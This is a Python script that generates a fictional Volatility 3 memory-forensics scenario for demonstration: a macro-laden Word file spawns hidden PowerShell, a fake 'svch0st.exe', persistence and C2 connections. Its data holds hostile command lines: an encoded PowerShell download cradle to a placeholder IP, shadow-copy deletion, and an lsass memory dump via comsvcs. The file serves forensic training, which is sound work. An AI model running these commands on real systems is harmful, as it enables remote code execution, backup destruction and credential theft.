"""Scénario de démonstration ENTIÈREMENT FICTIF, au format JSON de Volatility 3.

Adresses IP issues des plages réservées à la documentation (RFC 5737).
"""
import base64

DAY = "2026-03-14T"
PAYLOAD = "IEX (New-Object Net.WebClient).DownloadString('http://203.0.113.45/stage.ps1')"
ENCODED = base64.b64encode(PAYLOAD.encode("utf-16-le")).decode()
SYS = "C:\\Windows\\System32\\"
TEMP = "C:\\Users\\demo\\AppData\\Local\\Temp\\"
OFFICE = "C:\\Program Files\\Microsoft Office\\root\\Office16\\WINWORD.EXE"

# pid, ppid, nom, heure, threads, handles, chemin, commande
PROCESSES = [
    (4, 0, "System", "08:00:01", 160, 3100, "", ""),
    (356, 4, "smss.exe", "08:00:01", 2, 53, SYS + "smss.exe", None),
    (472, 464, "csrss.exe", "08:00:04", 11, 520, SYS + "csrss.exe", None),
    (548, 464, "wininit.exe", "08:00:05", 1, 160, SYS + "wininit.exe", None),
    (660, 548, "services.exe", "08:00:05", 8, 610, SYS + "services.exe", None),
    (680, 548, "lsass.exe", "08:00:05", 9, 1350, SYS + "lsass.exe", None),
    (792, 660, "svchost.exe", "08:00:06", 14, 920, SYS + "svchost.exe", SYS + "svchost.exe -k DcomLaunch -p"),
    (900, 660, "svchost.exe", "08:00:06", 10, 710, SYS + "svchost.exe", SYS + "svchost.exe -k RPCSS -p"),
    (1012, 660, "svchost.exe", "08:00:07", 22, 780, SYS + "svchost.exe", SYS + "svchost.exe -k netsvcs -p"),
    (1104, 660, "svchost.exe", "08:00:07", 18, 640, SYS + "svchost.exe", SYS + "svchost.exe -k LocalService -p"),
    (1236, 660, "svchost.exe", "08:00:07", 7, 380, SYS + "svchost.exe", SYS + "svchost.exe -k NetworkService -p"),
    (1580, 660, "spoolsv.exe", "08:00:09", 9, 440, SYS + "spoolsv.exe", None),
    (2044, 660, "MsMpEng.exe", "08:00:11", 31, 870, "C:\\ProgramData\\Microsoft\\Windows Defender\\Platform\\MsMpEng.exe", None),
    (2488, 660, "SearchIndexer.", "08:00:20", 15, 690, SYS + "SearchIndexer.exe", None),
    (3012, 1012, "taskhostw.exe", "08:12:02", 6, 260, SYS + "taskhostw.exe", None),
    (3320, 3264, "explorer.exe", "08:12:03", 58, 2300, "C:\\Windows\\explorer.exe", "C:\\Windows\\Explorer.EXE"),
    (3604, 792, "RuntimeBroker.", "08:12:08", 5, 310, SYS + "RuntimeBroker.exe", None),
    (4120, 3320, "msedge.exe", "08:20:14", 34, 1180, "C:\\Program Files (x86)\\Microsoft\\Edge\\Application\\msedge.exe", None),
    (4388, 4120, "msedge.exe", "08:20:15", 14, 330, "C:\\Program Files (x86)\\Microsoft\\Edge\\Application\\msedge.exe", None),
    (4700, 3320, "notepad.exe", "08:45:31", 3, 120, SYS + "notepad.exe", None),
    (5216, 3320, "WINWORD.EXE", "09:14:02", 24, 960, OFFICE,
     f'"{OFFICE}" /n "C:\\Users\\demo\\Downloads\\facture_mars.docm"'),
    (5560, 5216, "powershell.exe", "09:14:37", 17, 640, SYS + "WindowsPowerShell\\v1.0\\powershell.exe",
     f"powershell.exe -nop -w hidden -enc {ENCODED}"),
    (5572, 5560, "conhost.exe", "09:14:37", 4, 110, SYS + "conhost.exe", None),
    (6032, 5560, "svch0st.exe", "09:15:12", 6, 210, TEMP + "svch0st.exe", TEMP + "svch0st.exe -connect"),
    (6344, 6032, "cmd.exe", "09:18:44", 1, 70, SYS + "cmd.exe",
     "cmd.exe /c vssadmin delete shadows /all /quiet"),
    (6608, 6032, "rundll32.exe", "09:21:06", 3, 190, SYS + "rundll32.exe",
     "rundll32.exe C:\\Windows\\System32\\comsvcs.dll, MiniDump 680 C:\\Users\\Public\\l.dmp full"),
]


def demo_raw():
    pslist, cmdline, dlls = [], [], []
    for pid, ppid, name, time, threads, handles, path, command in PROCESSES:
        row = {"PID": pid, "PPID": ppid, "ImageFileName": name, "Threads": threads,
               "Handles": handles, "SessionId": 1 if pid > 3000 else 0,
               "CreateTime": DAY + time + "+00:00", "ExitTime": None}
        pslist.append(row)
        if pid > 4:
            cmdline.append({"PID": pid, "Process": name, "Args": command or path})
            full = path.rsplit("\\", 1)[-1]
            modules = [(full, path), ("ntdll.dll", SYS + "ntdll.dll"),
                       ("KERNEL32.DLL", SYS + "KERNEL32.DLL")]
            modules += [(f"module{i}.dll", SYS + f"module{i}.dll") for i in range(threads % 9 + 3)]
            if pid == 3320:
                modules.append(("wmiutil32.dll", TEMP + "wmiutil32.dll"))
            for index, (mod, mod_path) in enumerate(modules):
                dlls.append({"PID": pid, "Process": name, "Base": 0x7FF600000000 + index * 0x100000,
                             "Name": mod, "Path": mod_path, "LoadTime": DAY + time + "+00:00"})
    hidden = {"PID": 7012, "PPID": 6032, "ImageFileName": "wupdater.exe", "Threads": 3,
              "Handles": 95, "SessionId": 1, "CreateTime": DAY + "09:23:50+00:00", "ExitTime": None}

    def conn(pid, owner, laddr, lport, faddr, fport, state, time, proto="TCPv4"):
        return {"Proto": proto, "LocalAddr": laddr, "LocalPort": lport, "ForeignAddr": faddr,
                "ForeignPort": fport, "State": state, "PID": pid, "Owner": owner,
                "Created": DAY + time + "+00:00"}

    ip = "192.168.1.25"
    network = [
        conn(900, "svchost.exe", "0.0.0.0", 135, "0.0.0.0", 0, "LISTENING", "08:00:06"),
        conn(4, "System", ip, 445, "0.0.0.0", 0, "LISTENING", "08:00:08"),
        conn(1236, "svchost.exe", ip, 49702, "192.168.1.1", 53, "ESTABLISHED", "08:02:10"),
        conn(4120, "msedge.exe", ip, 50112, "198.51.100.10", 443, "ESTABLISHED", "08:20:19"),
        conn(4120, "msedge.exe", ip, 50113, "198.51.100.11", 443, "CLOSED", "08:20:21"),
        conn(5560, "powershell.exe", ip, 50340, "203.0.113.45", 80, "CLOSE_WAIT", "09:14:40"),
        conn(6032, "svch0st.exe", ip, 50377, "203.0.113.99", 4444, "ESTABLISHED", "09:15:15"),
        conn(3320, "explorer.exe", ip, 50402, "203.0.113.99", 8443, "ESTABLISHED", "09:19:30"),
    ]

    def region(pid, name, start, hexdump):
        return {"PID": pid, "Process": name, "Start VPN": start, "End VPN": start + 0xFFFF,
                "Protection": "PAGE_EXECUTE_READWRITE", "Hexdump": hexdump,
                "Disasm": "(données de démonstration)"}

    malfind = [
        region(3320, "explorer.exe", 0x3A10000,
               "4d 5a 90 00 03 00 00 00 04 00 00 00 ff ff 00 00"),
        region(2044, "MsMpEng.exe", 0x1F4C0000,
               "00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00"),
    ]

    def service(pid, name, display, binary, state="SERVICE_RUNNING"):
        return {"PID": pid, "Name": name, "Display": display, "State": state,
                "Start": "SERVICE_AUTO_START", "Type": "SERVICE_WIN32_OWN_PROCESS",
                "Binary": binary}

    services = [
        service(1580, "Spooler", "Print Spooler", SYS + "spoolsv.exe"),
        service(2044, "WinDefend", "Microsoft Defender", "C:\\ProgramData\\Microsoft\\Windows Defender\\Platform\\MsMpEng.exe"),
        service(1012, "Schedule", "Task Scheduler", SYS + "svchost.exe -k netsvcs -p"),
        service(6032, "WinUpdSvc", "Windows Update Helper", TEMP + "svch0st.exe"),
    ]

    def run(name, data, time):
        return {"Last Write Time": DAY + time + "+00:00", "Type": "REG_SZ", "Name": name,
                "Key": "NTUSER.DAT\\Software\\Microsoft\\Windows\\CurrentVersion\\Run", "Data": data}

    return {
        "info": [{"Variable": "Source", "Value": "DÉMONSTRATION - données fictives"},
                 {"Variable": "Système", "Value": "Windows 10 x64 (fictif)"},
                 {"Variable": "SystemTime", "Value": DAY + "09:30:00+00:00"}],
        "pslist": pslist, "psscan": pslist + [hidden], "cmdline": cmdline, "netscan": network,
        "malfind": malfind, "dlllist": dlls, "svcscan": services,
        "runkeys": [
            run("OneDrive", "\"C:\\Users\\demo\\AppData\\Local\\Microsoft\\OneDrive\\OneDrive.exe\" /background", "09:16:02"),
            run("WinUpdate", TEMP + "svch0st.exe", "09:16:02")],
    }
